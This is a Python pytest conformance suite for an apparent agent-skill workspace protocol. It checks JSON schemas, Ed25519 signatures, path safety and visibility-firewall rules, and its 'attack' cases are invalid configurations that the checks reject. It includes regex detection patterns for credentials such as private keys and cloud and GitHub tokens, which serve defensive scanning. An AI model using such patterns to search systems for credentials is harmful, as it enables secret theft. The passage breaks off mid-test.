"""Draft 2020-12 JSON Schema, Ed25519 cryptographic vector, and SPEC.md §7 conformance tests (R03)."""

from __future__ import annotations

import base64
import copy
import json
import math
import re
from datetime import UTC, datetime
from pathlib import Path
from typing import Any
from urllib.parse import urlsplit

import pytest
from cryptography.exceptions import InvalidSignature
from cryptography.hazmat.primitives.asymmetric.ed25519 import Ed25519PrivateKey, Ed25519PublicKey
from jsonschema import Draft202012Validator, FormatChecker

ROOT = Path(__file__).resolve().parents[1]
SCHEMAS_DIR = ROOT / "schemas"
VALID_DIR = ROOT / "examples" / "valid"
INVALID_DIR = ROOT / "examples" / "invalid"

DEFAULT_NOW_UTC = datetime(2026, 12, 11, 1, 0, 0, tzinfo=UTC)

VISIBILITY_RANK = {
    "local-only": 0,
    "private": 1,
    "commercial": 2,
    "public": 3,
}

WINDOWS_RESERVED_NAMES = {
    "con", "prn", "aux", "nul",
    *(f"com{i}" for i in range(1, 10)),
    *(f"lpt{i}" for i in range(1, 10)),
}

ALLOWED_HOME_SKILL_PREFIXES = (
    "${HOME}/.claude/skills",
    "${HOME}/.agents/skills",
    "${HOME}/.codex/skills",
    "${HOME}/.cursor/skills",
    "${HOME}/.gemini/skills",
)

SECRET_PATTERNS = [
    ("pem-private-key", re.compile("BEGIN " + "(?:RSA |EC |OPENSSH |ENCRYPTED )?" + "PRIVATE KEY")),
    ("github-token", re.compile(r"\b(?:ghp|gho|ghu|ghs|ghr)" + r"_[A-Za-z0-9]{20,}\b")),
    ("github-pat", re.compile(r"\bgithub_pat" + r"_[A-Za-z0-9_]{20,}\b")),
    ("api-key-sk", re.compile(r"\bsk" + r"-(?:ant-|proj-)?[A-Za-z0-9_-]{20,}\b")),
    ("aws-access-key", re.compile(r"\bAKIA" + r"[0-9A-Z]{16}\b")),
    ("google-api-key", re.compile(r"\bAIza" + r"[0-9A-Za-z_-]{35}\b")),
    ("gitlab-pat", re.compile(r"\bglpat" + r"-[A-Za-z0-9_-]{20,}\b")),
    ("slack-token", re.compile(r"\bxox[baprs]" + r"-[A-Za-z0-9-]{10,}\b")),
    ("bearer-token", re.compile(r"\bBearer\s+[A-Za-z0-9._-]{20,}\b")),
]

PERSONAL_PATH_PATTERN = re.compile(r"(?:[a-z]:\\users\\|/users/|/home/|%userprofile%)", re.IGNORECASE)

B58_ALPHABET = "123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz"
B58_INDEX = {ch: idx for idx, ch in enumerate(B58_ALPHABET)}

SCHEMA_MAP = {
    "workspace-manifest.json": "workspace-manifest.v1.schema.json",
    "skill-package.json": "skill-package.v1.schema.json",
    "entitlement-receipt.json": "entitlement-receipt.v1.schema.json",
    "zone-mission-lock.json": "zone-mission-lock.v1.schema.json",
    "human-identity-boundary.json": "human-identity-boundary.v1.schema.json",
    "knowledge-graph.json": "knowledge-graph.v2.schema.json",
    "cognition-profile.json": "cognition-profile.v1.schema.json",
}


def parse_json_strict(raw: str) -> Any:
    """Parse JSON while strictly rejecting duplicate object keys and NaN/Infinity (SPEC §7)."""

    def _no_dups(pairs: list[tuple[str, Any]]) -> dict[str, Any]:
        out: dict[str, Any] = {}
        for k, v in pairs:
            if k in out:
                raise ValueError(f"Duplicate JSON object key rejected: {k}")
            out[k] = v
        return out

    def _reject_constant(val: str) -> Any:
        raise ValueError(f"Non-finite JSON constant rejected: {val}")

    return json.loads(raw, object_pairs_hook=_no_dups, parse_constant=_reject_constant)


def load_json(path: Path) -> Any:
    return parse_json_strict(path.read_text(encoding="utf-8"))


def load_validator(schema_name: str) -> Draft202012Validator:
    schema = load_json(SCHEMAS_DIR / schema_name)
    Draft202012Validator.check_schema(schema)
    return Draft202012Validator(schema, format_checker=FormatChecker())


def b58encode(data: bytes) -> str:
    num = int.from_bytes(data, "big")
    chars: list[str] = []
    while num > 0:
        num, rem = divmod(num, 58)
        chars.append(B58_ALPHABET[rem])
    pad = len(data) - len(data.lstrip(b"\x00"))
    return ("1" * pad) + "".join(reversed(chars))


def b58decode(data: str) -> bytes:
    num = 0
    for ch in data:
        if ch not in B58_INDEX:
            raise ValueError("Invalid base58btc character")
        num = num * 58 + B58_INDEX[ch]
    raw = num.to_bytes((num.bit_length() + 7) // 8, "big") if num else b""
    pad = len(data) - len(data.lstrip("1"))
    return (b"\x00" * pad) + raw


def decode_ed25519_did_key(did: str) -> Ed25519PublicKey:
    if not did.startswith("did:key:z"):
        raise ValueError("Unsupported DID format; expected Ed25519 did:key")
    decoded = b58decode(did[len("did:key:z") :])
    if len(decoded) != 34 or decoded[:2] != b"\xed\x01":
        raise ValueError("DID is not a valid Ed25519 multicodec did:key")
    return Ed25519PublicKey.from_public_bytes(decoded[2:])


def jcs_serialize(obj: Any) -> str:
    """RFC 8785 JCS serializer with UTF-16 code-unit key sort; forbids floats in v0.1 signed payloads."""
    if obj is None or isinstance(obj, bool):
        return json.dumps(obj)
    if isinstance(obj, int):
        return str(obj)
    if isinstance(obj, float):
        raise TypeError("Floating-point numbers are forbidden in v0.1 signed JCS payloads")
    if isinstance(obj, str):
        return json.dumps(obj, ensure_ascii=False)
    if isinstance(obj, list):
        return "[" + ",".join(jcs_serialize(item) for item in obj) + "]"
    if isinstance(obj, dict):
        items = sorted(obj.items(), key=lambda kv: kv[0].encode("utf-16-be"))
        return "{" + ",".join(f"{json.dumps(k, ensure_ascii=False)}:{jcs_serialize(v)}" for k, v in items) + "}"
    raise ValueError(f"Unsupported type for JCS serialization: {type(obj).__name__}")


def jcs_bytes(obj: Any) -> bytes:
    return jcs_serialize(obj).encode("utf-8")


def verify_ed25519_envelope(doc: dict[str, Any], did: str, domain_prefix: str, sig_path: tuple[str, str]) -> str | None:
    try:
        pub = decode_ed25519_did_key(did)
        sig_b64 = doc[sig_path[0]][sig_path[1]]
        sig = base64.urlsafe_b64decode(sig_b64)
        unsigned = copy.deepcopy(doc)
        unsigned[sig_path[0]].pop(sig_path[1], None)
        payload = domain_prefix.encode("utf-8") + jcs_bytes(unsigned)
        pub.verify(sig, payload)
        return None
    except (TypeError, ValueError, KeyError, InvalidSignature):
        return f"Ed25519 signature verification failed for {sig_path[0]}"


def iter_strings(obj: Any, path: str = "$"):
    if isinstance(obj, str):
        yield path, obj
    elif isinstance(obj, dict):
        for k, v in obj.items():
            yield f"{path}.{k}", k
            yield from iter_strings(v, f"{path}.{k}")
    elif isinstance(obj, list):
        for idx, item in enumerate(obj):
            yield from iter_strings(item, f"{path}[{idx}]")


def check_safe_path(
    raw: str,
    *,
    allow_home_skills: bool = False,
    is_target: bool = False,
    allow_root_dot: bool = False,
) -> list[str]:
    """Enforce SPEC §3.1 segment-level path safety (never echoes raw path)."""
    errors: list[str] = []
    if not isinstance(raw, str) or not raw:
        return ["Empty or non-string path"]
    if allow_root_dot and not is_target and raw == ".":
        return []
    if any(ord(ch) < 32 or ord(ch) == 127 for ch in raw):
        errors.append("Path contains ASCII control character")
    if "\\" in raw or ":" in raw or "%" in raw:
        errors.append("Path contains forbidden separator or variable character")

    rest = raw
    if raw.startswith("${HOME}/"):
        if not allow_home_skills:
            errors.append("${HOME} prefix not permitted for this path field")
            return errors
        if not any(raw == p or raw.startswith(p + "/") for p in ALLOWED_HOME_SKILL_PREFIXES):
            errors.append("${HOME} target path outside allowlisted agent skill directories")
            return errors
        rest = raw[len("${HOME}/") :]
    elif "$" in raw or raw.startswith(("~", "/")):
        errors.append("Path must be relative (no absolute, tilde, or unallowed variable prefix)")
        return errors

    if is_target and rest in (".", ""):
        errors.append("Target path cannot be workspace root")

    for seg in rest.split("/"):
        if seg in ("", ".", ".."):
            errors.append("Path contains empty, dot, or parent-traversal segment")
            break
        if seg.endswith((".", " ")):
            errors.append("Path segment has trailing dot or space")
            break
        stem = seg.split(".", 1)[0].casefold()
        if stem in WINDOWS_RESERVED_NAMES:
            errors.append("Path segment uses reserved Windows device name")
            break
        if is_target and seg.casefold() in (".git", ".ssh"):
            errors.append("Target path cannot write into .git or .ssh")
            break
    return errors


def norm_rel(path: str) -> str:
    if path == ".":
        return ""
    return "/".join(seg.casefold() for seg in path.strip("/").split("/"))


def path_contains(parent: str, child: str) -> bool:
    p = norm_rel(parent)
    c = norm_rel(child)
    if p == "":
        return True
    return c == p or c.startswith(p + "/")


def path_overlaps(a: str, b: str) -> bool:
    return path_contains(a, b) or path_contains(b, a)


def parse_iso_utc(value: str) -> datetime:
    dt = datetime.fromisoformat(value)
    if dt.tzinfo is None:
        return dt.replace(tzinfo=UTC)
    return dt.astimezone(UTC)


def check_semantics(
    doc: dict[str, Any],
    *,
    trusted_publishers: list[dict[str, Any]] | None = None,
    trusted_issuers: list[dict[str, Any]] | None = None,
    now_utc: datetime = DEFAULT_NOW_UTC,
) -> list[str]:
    """Enforce all SPEC.md §7 mandatory conformance checks (zero-echo error formatting)."""
    errors: list[str] = []

    # 1. Defense-in-depth secret, URL userinfo, and personal machine-path scan (never echo secret values)
    for field_path, text in iter_strings(doc):
        for label, pat in SECRET_PATTERNS:
            if pat.search(text):
                errors.append(f"Raw secret pattern detected ({label}) at {field_path}")
        if PERSONAL_PATH_PATTERN.search(text):
            errors.append(f"Hardcoded personal machine path detected at {field_path}")
        lower_text = text.lower()
        if lower_text.startswith(("http://", "https://", "ssh://")):
            parsed = urlsplit(text)
            if parsed.password is not None or (
                parsed.username is not None and lower_text.startswith(("http://", "https://"))
            ):
                errors.append(f"URL contains forbidden embedded userinfo credentials at {field_path}")

    sv = doc.get("schema_version")

    # 2. Workspace manifest
    if sv == "harmonizer.workspace.v1":
        # Duplicate publisher / issuer DIDs
        seen_pub_dids: set[str] = set()
        for tp in doc.get("trusted_publishers", []):
            if tp["publisher_did"] in seen_pub_dids:
                errors.append("Duplicate publisher_did in trusted_publishers")
            seen_pub_dids.add(tp["publisher_did"])

        seen_iss_dids: set[str] = set()
        for ti in doc.get("trusted_issuers", []):
            if ti["issuer_did"] in seen_iss_dids:
                errors.append("Duplicate issuer_did in trusted_issuers")
            seen_iss_dids.add(ti["issuer_did"])

        projects = doc.get("projects", [])
        proj_ids: set[str] = set()
        for proj in projects:
            pid = proj["id"]
            if pid in proj_ids:
                errors.append(f"Duplicate project id: {pid}")
            proj_ids.add(pid)
            errors.extend(check_safe_path(proj["path"], allow_root_dot=True))

        # Project nesting: no stricter project inside a more public project, and no Git <-> local-only overlap
        for child in projects:
            for parent in projects:
                if parent["id"] == child["id"]:
                    continue
                if path_contains(parent["path"], child["path"]):
                    if VISIBILITY_RANK[child["visibility"]] < VISIBILITY_RANK[parent["visibility"]]:
                        errors.append(
                            f"Visibility firewall violation: stricter project {child['id']} ({child['visibility']}) "
                            f"nested inside {parent['id']} ({parent['visibility']})"
                        )
                    if child["visibility"] == "local-only" and parent["git_repo"]:
                        errors.append(
                            f"Visibility firewall violation: local-only project {child['id']} "
                            f"nested inside Git project {parent['id']}"
                        )
                    if parent["visibility"] == "local-only" and child["git_repo"]:
                        errors.append(
                            f"Visibility firewall violation: Git project {child['id']} "
                            f"nested inside local-only project {parent['id']}"
                        )

        # Effective source tier (bidirectional overlap across source.path and source.path/<skill>)
        src_by_id: dict[str, dict[str, Any]] = {}
        eff_src_rank: dict[str, int] = {}
        for src in doc.get("skill_sources", []):
            sid = src["id"]
            if sid in src_by_id:
                errors.append(f"Duplicate skill_source id: {sid}")
            src_by_id[sid] = src
            errors.extend(check_safe_path(src["path"]))
            if src.get("entitlement_receipt_path"):
                errors.extend(check_safe_path(src["entitlement_receipt_path"]))

            candidate_paths = [src["path"], *(f"{src['path']}/{sk}" for sk in src.get("skills", []))]
            overlapping_ranks = [
                VISIBILITY_RANK[p["visibility"]]
                for p in projects
                if any(path_overlaps(p["path"], q) for q in candidate_paths)
            ]
            declared_rank = VISIBILITY_RANK[src["visibility"]]
            if overlapping_ranks and declared_rank > min(overlapping_ranks):
                errors.append(
                    f"Visibility firewall violation: source {sid} overlaps stricter project path and relabels upward"
                )
            eff_src_rank[sid] = min([declared_rank, *overlapping_ranks])

        # Effective target audience (bidirectional overlap across target.path and target.path/<skill>)
        seen_target_ids: set[str] = set()
        for target in doc.get("agent_targets", []):
            tid = target["id"]
            if tid in seen_target_ids:
                errors.append(f"Duplicate agent_target id: {tid}")
            seen_target_ids.add(tid)
            errors.extend(check_safe_path(target["path"], allow_home_skills=True, is_target=True))

            included_skills = [
                sk
                for sid in target.get("include_sources", [])
                if sid in src_by_id
                for sk in src_by_id[sid].get("skills", [])
            ]
            overlapping_ranks: list[int] = []
            if not target["path"].startswith("${HOME}/"):
                candidate_paths = [target["path"], *(f"{target['path']}/{sk}" for sk in included_skills)]
                overlapping_ranks = [
                    VISIBILITY_RANK[p["visibility"]]
                    for p in projects
                    if any(path_overlaps(p["path"], q) for q in candidate_paths)
                ]
                if not overlapping_ranks:
                    errors.append(
                        f"UNKNOWN target audience: workspace target {tid} does not overlap any declared project"
                    )
            eff_audience_rank = max([VISIBILITY_RANK[target["audience"]], *overlapping_ranks])
            for sid in target.get("include_sources", []):
                if sid not in src_by_id:
                    errors.append(f"Target {tid} references unknown skill_source: {sid}")
                    continue
                if eff_src_rank[sid] < eff_audience_rank:
                    errors.append(
                        f"Visibility firewall violation: source {sid} (effective rank {eff_src_rank[sid]}) "
                        f"cannot flow to target {tid} (effective audience rank {eff_audience_rank})"
                    )

        # Duplicate MCP server IDs
        seen_mcp_ids: set[str] = set()
        for mcp in doc.get("mcp_servers", []):
            if mcp["id"] in seen_mcp_ids:
                errors.append(f"Duplicate mcp_server id: {mcp['id']}")
            seen_mcp_ids.add(mcp["id"])

        # Zone containment (bidirectional overlap) + onboarding_pack_path target & audience checks
        zone = doc.get("zone", {})
        if zone:
            errors.extend(check_safe_path(zone["local_root"], is_target=True))
            cloud_rank = VISIBILITY_RANK[zone["cloud_audience"]]
            for p in projects:
                if path_overlaps(p["path"], zone["local_root"]):
                    if p["visibility"] in ("public", "commercial"):
                        errors.append(
                            f"Visibility firewall violation: zone local_root overlaps {p['visibility']} project {p['id']}"
                        )
                    if zone["storage_adapter"] != "none":
                        if p["visibility"] == "local-only":
                            errors.append(
                                f"Visibility firewall violation: cloud-synced zone local_root overlaps local-only project {p['id']}"
                            )
                        elif VISIBILITY_RANK[p["visibility"]] < cloud_rank:
                            errors.append(
                                f"Visibility firewall violation: zone local_root overlaps stricter project {p['id']} "
                                f"than cloud_audience ({zone['cloud_audience']})"
                            )

            pack_path = zone.get("onboarding_pack_path")
            pack_audience_rank: int | None = None
            if pack_path:
                errors.extend(check_safe_path(pack_path, is_target=True))
                pack_overlaps = [
                    VISIBILITY_RANK[p["visibility"]] for p in projects if path_overlaps(p["path"], pack_path)
                ]
                if pack_overlaps:
                    pack_audience_rank = max(pack_overlaps)

            for sid in zone.get("onboarding_include_sources", []):
                if sid not in src_by_id:
                    errors.append(f"Zone onboarding references unknown skill_source: {sid}")
                    continue
                if zone["storage_adapter"] != "none" and eff_src_rank[sid] < cloud_rank:
                    errors.append(
                        f"Visibility firewall violation: Zone cloud audience ({zone['cloud_audience']}) "
                        f"cannot include stricter source {sid}"
                    )
                if pack_audience_rank is not None and eff_src_rank[sid] < pack_audience_rank:
                    errors.append(
                        f"Visibility firewall violation: onboarding_pack_path audience (rank {pack_audience_rank}) "
                        f"cannot include stricter source {sid}"
                    )

    # 3. Skill package (directory match, non-self-hash, case-colliding files, Ed25519 + fail-closed trusted_publishers)
    elif sv == "harmonizer.skill_package.v1":
        hashes = doc.get("file_sha256", {})
        if "harmonizer-package.json" in hashes:
            errors.append("Manifest harmonizer-package.json cannot list its own SHA-256")
        seen_files: set[str] = set()
        for fpath in hashes:
            errors.extend(check_safe_path(fpath))
            nf = norm_rel(fpath)
            if nf in seen_files:
                errors.append("Case-colliding path in file_sha256")
            seen_files.add(nf)
        for skill in doc.get("skills", []):
            md_path = skill["skill_md_path"]
            errors.extend(check_safe_path(md_path))
            parts = md_path.split("/")
            if len(parts) < 2 or parts[-2] != skill["name"]:
                errors.append(f"Skill name {skill['name']} does not match parent folder of {md_path}")
            if md_path not in hashes:
                errors.append(f"Missing file_sha256 entry for {md_path}")
            for script_path in skill.get("bundled_scripts", []):
                errors.extend(check_safe_path(script_path))
                if script_path not in hashes:
                    errors.append(f"Missing file_sha256 entry for bundled script {script_path}")
        prov = doc.get("provenance", {})
        pub_did = prov.get("publisher_did", "")
        pkg_id = doc.get("package_id", "")
        sig_err = verify_ed25519_envelope(doc, pub_did, prov.get("domain_prefix", ""), ("provenance", "signature"))
        if sig_err:
            errors.append(sig_err)
        if not trusted_publishers:
            errors.append(f"UNTRUSTED package publisher for {pkg_id}: no trusted_publishers configured")
        else:
            authorized = any(
                tp["publisher_did"] == pub_did and pkg_id in tp["allowed_packages"]
                for tp in trusted_publishers
            )
            if not authorized:
                errors.append(f"UNTRUSTED package publisher for {pkg_id}")

    # 4. Entitlement receipt (real Ed25519 verify + fail-closed trusted_issuers + expiry check)
    elif sv == "harmonizer.entitlement.v1":
        issuer_did = doc.get("issuer", {}).get("did", "")
        grant = doc.get("grant", {})
        pkg_id = grant.get("package_id", "")
        proof = doc.get("proof", {})
        sig_err = verify_ed25519_envelope(doc, issuer_did, proof.get("domain_prefix", ""), ("proof", "signature"))
        if sig_err:
            errors.append(sig_err)
        if not trusted_issuers:
            errors.append(f"UNTRUSTED receipt issuer for package {pkg_id}: no trusted_issuers configured")
        else:
            authorized = any(
                ti["issuer_did"] == issuer_did and pkg_id in ti["allowed_packages"]
                for ti in trusted_issuers
            )
            if not authorized:
                errors.append(f"UNTRUSTED receipt issuer for package {pkg_id}")
        expires_raw = grant.get("expires_utc")
        issued_raw = grant.get("issued_utc")
        if expires_raw is not None:
            try:
                exp_dt = parse_iso_utc(expires_raw)
                if issued_raw and exp_dt <= parse_iso_utc(issued_raw):
                    errors.append("Receipt expires_utc must be later than issued_utc")
                if exp_dt < now_utc:
                    errors.append("Entitlement receipt has expired")
            except ValueError:
                errors.append("Invalid receipt timestamp format")

    # 5. Zone mission lock (canonical owned_files, review & clearance integrity, finite min/max bounds)
    elif sv == "harmonizer.zone_mission.v1":
        repo_id = doc["repo_id"]
        seen_owned: set[str] = set()
        for fpath in doc.get("owned_files", []):
            errors.extend(check_safe_path(fpath))
            if not fpath.startswith(repo_id + "/"):
                errors.append(f"owned_files entry must begin with repo_id prefix '{repo_id}/'")
            normed = norm_rel(fpath)
            if normed in seen_owned:
                errors.append("Duplicate owned_files entry after case-folding normalization")
            seen_owned.add(normed)
        if doc.get("git_worktree"):
            errors.extend(check_safe_path(doc["git_worktree"]))

        rc = doc.get("review_contract")
        if rc:
            contributors = {c.strip().casefold() for c in rc["contributors"]}
            if doc["owner_seat"].strip().casefold() not in contributors:
                errors.append("owner_seat must appear in review_contract.contributors")
            if doc.get("result_commit") and doc["result_commit"].strip() != rc["target_revision"].strip():
                errors.append("result_commit does not match review_contract.target_revision")

            crit_map: dict[str, dict[str, Any]] = {}
            for c in rc["criteria"]:
                if c["id"] in crit_map:
                    errors.append(f"Duplicate criterion id in review_contract: {c['id']}")
                for bound_key in ("min", "max"):
                    if bound_key in c and (isinstance(c[bound_key], bool) or not math.isfinite(c[bound_key])):
                        errors.append(f"Criterion {c['id']} has non-finite {bound_key} bound")
                if "min" in c and "max" in c and math.isfinite(c["min"]) and math.isfinite(c["max"]) and c["min"] > c["max"]:
                    errors.append(f"Criterion {c['id']} has min > max")
                crit_map[c["id"]] = c

            rec = rc.get("record")
            if rec:
                reviewer = rec["reviewer"].strip().casefold()
                starter = rec["reviewer_started_by"].strip().casefold()
                result_ids = [r["id"] for r in rec["results"]]
                if len(result_ids) != len(set(result_ids)):
                    errors.append("Duplicate criterion id in review results")
                if set(result_ids) != set(crit_map):
                    errors.append("Review result ids do not match review_contract criteria")

                for r in rec["results"]:
                    c = crit_map.get(r["id"], {})
                    obs = r.get("observed")
                    if obs is not None and (isinstance(obs, bool) or not math.isfinite(obs)):
                        errors.append(f"Criterion {r['id']} has non-finite observed value")
                        continue
                    has_bounds = "min" in c or "max" in c
                    if has_bounds and r["outcome"] == "met":
                        if obs is None:
                            errors.append(f"Numeric criterion {r['id']} marked met without observed value")
                        elif ("min" in c and obs < c["min"]) or ("max" in c and obs > c["max"]):
                            errors.append(f"Numeric criterion {r['id']} marked met outside allowed bounds")

                eligible = (
                    reviewer not in contributors
                    and starter not in contributors
                    and not rec["saw_other_verdicts"]
                    and rec["reviewed_revision"].strip() == rc["target_revision"].strip()
                )
                all_met = all(r["outcome"] == "met" for r in rec["results"])
                if rec["disposition"] == "READY_FOR_HUMAN":
                    if not eligible:
                        errors.append("Non-self-clearance violation: ineligible reviewer claimed READY_FOR_HUMAN")
                    if not all_met:
                        errors.append("READY_FOR_HUMAN claimed despite unmet or unknown criterion")

    # 6. Human identity boundary (seats hosting vs model_exposure)
    elif sv == "harmonizer.identity.v1":
        seat_hosting: dict[str, str] = {}
        for seat in doc.get("seats", []):
            sid = seat["id"]
            if sid in seat_hosting:
                errors.append(f"Duplicate seat id: {sid}")
            seat_hosting[sid] = seat["hosting"]
        pb = doc.get("profile_boundaries", {})
        for key in ("knowledge_graph", "cognition_profile"):
            ref = pb.get(key, {})
            if ref.get("path"):
                errors.extend(check_safe_path(ref["path"]))
            for seat_id in ref.get("authorized_seats", []):
                if seat_id not in seat_hosting:
                    errors.append(f"Profile boundary {key} references unregistered seat: {seat_id}")
                elif ref.get("model_exposure") == "local_model_only" and seat_hosting[seat_id] != "local":
                    errors.append(
                        f"Model exposure violation: hosted seat {seat_id} listed on local_model_only profile {key}"
                    )

    # 7. Knowledge graph v2 (confirmed forbids ANY pending or rejected entries)
    elif sv == "harmonizer.knowledge_graph.v2":
        node_ids: set[str] = set()
        confirmed_count = 0
        unconfirmed_entries: list[str] = []
        for n in doc.get("nodes", []):
            if n["id"] in node_ids:
                errors.append(f"Duplicate node id: {n['id']}")
            node_ids.add(n["id"])
            if n["confirmation"]["status"] in ("confirmed", "corrected"):
                confirmed_count += 1
            else:
                unconfirmed_entries.append(n["id"])
        trust_ids: set[str] = set()
        for t in doc.get("taken_on_trust", []):
            if t["id"] in trust_ids:
                errors.append(f"Duplicate taken_on_trust id: {t['id']}")
            if t["id"] in node_ids:
                errors.append(f"ID appears in both nodes and taken_on_trust: {t['id']}")
            trust_ids.add(t["id"])
            if t.get("domain_id") is not None and t["domain_id"] not in node_ids:
                errors.append(f"Unresolved taken_on_trust domain_id: {t['domain_id']}")
            if t["confirmation"]["status"] in ("confirmed", "corrected"):
                confirmed_count += 1
            else:
                unconfirmed_entries.append(t["id"])
        for e in doc.get("edges", []):
            if e["from_id"] not in node_ids or e["to_id"] not in node_ids:
                errors.append(f"Dangling edge: {e['from_id']} -> {e['to_id']}")
        if doc.get("profile_status") == "confirmed":
            if confirmed_count == 0:
                errors.append("profile_status confirmed requires at least one confirmed entry")
            if unconfirmed_entries:
                errors.append("profile_status confirmed forbids pending or rejected entries")

    # 8. Cognition profile v1 (confirmed forbids ANY pending or rejected patterns)
    elif sv == "harmonizer.cognition_profile.v1":
        holdouts = set(doc.get("holdout_families", []))
        source_ids: set[str] = set()
        for src in doc.get("sources", []):
            if src["id"] in source_ids:
                errors.append(f"Duplicate source id: {src['id']}")
            source_ids.add(src["id"])
            if src["project_family"] in holdouts:
                errors.append(f"Holdout contamination: source {src['id']} belongs to held-out family")
        pattern_ids: set[str] = set()
        confirmed_patterns = 0
        unconfirmed_patterns: list[str] = []
        for pat in doc.get("patterns", []):
            if pat["id"] in pattern_ids:
                errors.append(f"Duplicate pattern id: {pat['id']}")
            pattern_ids.add(pat["id"])
            if pat["confirmation"]["status"] in ("confirmed", "corrected"):
                confirmed_patterns += 1
            else:
                unconfirmed_patterns.append(pat["id"])
            for ev in pat.get("evidence", []):
                if ev["source_id"] not in source_ids:
                    errors.append(f"Dangling evidence source_id in pattern {pat['id']}")
        if doc.get("profile_status") == "confirmed":
            if confirmed_patterns == 0:
                errors.append("profile_status confirmed requires at least one confirmed pattern")
            if unconfirmed_patterns:
                errors.append("profile_status confirmed forbids pending or rejected patterns")

    return errors


def validate_full(
    doc: dict[str, Any],
    schema_name: str,
    *,
    trusted_publishers: list[dict[str, Any]] | None = None,
    trusted_issuers: list[dict[str, Any]] | None = None,
    now_utc: datetime = DEFAULT_NOW_UTC,
) -> list[str]:
    """Validate schema (zero-echo error format) + full SPEC.md §7 semantic checks."""
    v = load_validator(schema_name)
    schema_errors = [
        f"Schema violation at {e.json_path} (rule: {e.validator})"
        for e in v.iter_errors(doc)
    ]
    semantic_errors = check_semantics(
        doc,
        trusted_publishers=trusted_publishers,
        trusted_issuers=trusted_issuers,
        now_utc=now_utc,
    )
    return schema_errors + semantic_errors


# --- Core Schema & Fixture Tests --------------------------------------------


@pytest.mark.parametrize("schema_path", sorted(SCHEMAS_DIR.glob("*.schema.json")))
def test_all_schemas_valid_draft_2020_12_with_github_ids(schema_path: Path) -> None:
    schema = load_json(schema_path)
    Draft202012Validator.check_schema(schema)
    assert schema["$schema"] == "https://json-schema.org/draft/2020-12/schema"
    assert schema["$id"].startswith("https://github.com/kupitzc/harmonizer-protocol/schemas/")


@pytest.mark.parametrize("example_name,schema_name", list(SCHEMA_MAP.items()))
def test_valid_examples_pass_full_conformance(example_name: str, schema_name: str) -> None:
    ws = load_json(VALID_DIR / "workspace-manifest.json")
    doc = load_json(VALID_DIR / example_name)
    errors = validate_full(
        doc,
        schema_name,
        trusted_publishers=ws["trusted_publishers"],
        trusted_issuers=ws["trusted_issuers"],
    )
    assert errors == [], f"{example_name} failed conformance: {errors}"


@pytest.mark.parametrize(
    "fixture_name,schema_name,expected_substring",
    [
        ("workspace-local-only-git.json", "workspace-manifest.v1.schema.json", "$.projects[2].git_repo"),
        ("workspace-target-relabel-bypass.json", "workspace-manifest.v1.schema.json", "Visibility firewall violation"),
        ("skill-package-tampered-signature.json", "skill-package.v1.schema.json", "Ed25519 signature verification failed"),
        ("entitlement-receipt-untrusted-issuer.json", "entitlement-receipt.v1.schema.json", "UNTRUSTED receipt issuer"),
        ("zone-self-clearance.json", "zone-mission-lock.v1.schema.json", "Non-self-clearance violation"),
        ("identity-proxy-enabled.json", "human-identity-boundary.v1.schema.json", "$.isolation_policy.allow_consumer_web_session_proxying"),
        ("knowledge-graph-public-visibility.json", "knowledge-graph.v2.schema.json", "$.visibility"),
        ("cognition-profile-holdout-leak.json", "cognition-profile.v1.schema.json", "Holdout contamination"),
    ],
)
def test_invalid_fixtures_all_7_schemas_rejected(
    fixture_name: str, schema_name: str, expected_substring: str
) -> None:
    ws = load_json(VALID_DIR / "workspace-manifest.json")
    doc = load_json(INVALID_DIR / fixture_name)
    errors = validate_full(
        doc,
        schema_name,
        trusted_publishers=ws["trusted_publishers"],
        trusted_issuers=ws["trusted_issuers"],
    )
    assert errors, f"Expected {fixture_name} to fail"
    assert any(expected_substring in e for e in errors), f"Expected '{expected_substring}' in {errors}"


# --- B1 (P0-2): Bidirectional Visibility Firewall Attacks -------------------


def test_b1_all_r02_firewall_attacks_blocked() -> None:
    ws = load_json(VALID_DIR / "workspace-manifest.json")

    # Attack 1: zone.local_root set to local-only vault with rclone enabled
    a1 = copy.deepcopy(ws)
    a1["zone"]["local_root"] = "local_records"
    errs = validate_full(a1, "workspace-manifest.v1.schema.json")
    assert any("overlaps local-only project" in e for e in errs)

    # Attack 2: zone.local_root = "projects" with rclone enabled (contains public + private projects)
    a2 = copy.deepcopy(ws)
    a2["zone"]["local_root"] = "projects"
    errs = validate_full(a2, "workspace-manifest.v1.schema.json")
    assert any("zone local_root overlaps public" in e for e in errs)

    # Attack 3: Zone inside private project with cloud_audience = public
    a3 = copy.deepcopy(ws)
    a3["zone"]["local_root"] = "projects/private-analytics/the_zone"
    a3["zone"]["cloud_audience"] = "public"
    errs = validate_full(a3, "workspace-manifest.v1.schema.json")
    assert any("overlaps stricter project private-analytics than cloud_audience" in e for e in errs)

    # Attack 4: onboarding_pack_path inside public repo holding commercial source
    a4 = copy.deepcopy(ws)
    a4["zone"]["onboarding_pack_path"] = "projects/open-core/PACK.md"
    errs = validate_full(a4, "workspace-manifest.v1.schema.json")
    assert any("onboarding_pack_path audience" in e for e in errs)

    # Attack 5: public source at "projects" with skill "private-analytics" -> public target
    a5 = copy.deepcopy(ws)
    a5["skill_sources"][0]["path"] = "projects"
    a5["skill_sources"][0]["skills"] = ["private-analytics"]
    errs = validate_full(a5, "workspace-manifest.v1.schema.json")
    assert any("overlaps stricter project path and relabels upward" in e for e in errs)

    # Attack 6: private skill named "open-core" synced to target at "projects"
    a6 = copy.deepcopy(ws)
    a6["skill_sources"][2]["skills"] = ["open-core"]
    a6["agent_targets"][0]["path"] = "projects"
    errs = validate_full(a6, "workspace-manifest.v1.schema.json")
    assert any("cannot flow to target claude-workspace (effective audience rank 3)" in e for e in errs)

    # Attack 7a: private project nested inside a public Git project
    a7a = copy.deepcopy(ws)
    a7a["projects"][1]["path"] = "projects/open-core/private-analytics"
    errs = validate_full(a7a, "workspace-manifest.v1.schema.json")
    assert any("stricter project private-analytics (private) nested inside open-core (public)" in e for e in errs)

    # Attack 7b: Git project nested inside local-only vault
    a7b = copy.deepcopy(ws)
    a7b["projects"][1]["path"] = "local_records/private-analytics"
    errs = validate_full(a7b, "workspace-manifest.v1.schema.json")
    assert any("Git project private-analytics nested inside local-only project local-vault" in e for e in errs)

    # Attack 8: Undeclared workspace target folder reports UNKNOWN (never passes)
    a8 = copy.deepcopy(ws)
    a8["agent_targets"][0]["path"] = "undeclared_folder/skills"
    errs = validate_full(a8, "workspace-manifest.v1.schema.json")
    assert any("UNKNOWN target audience" in e for e in errs)

    # Positive check (P2): workspace root "." is allowed as a project path
    root_ws = copy.deepcopy(ws)
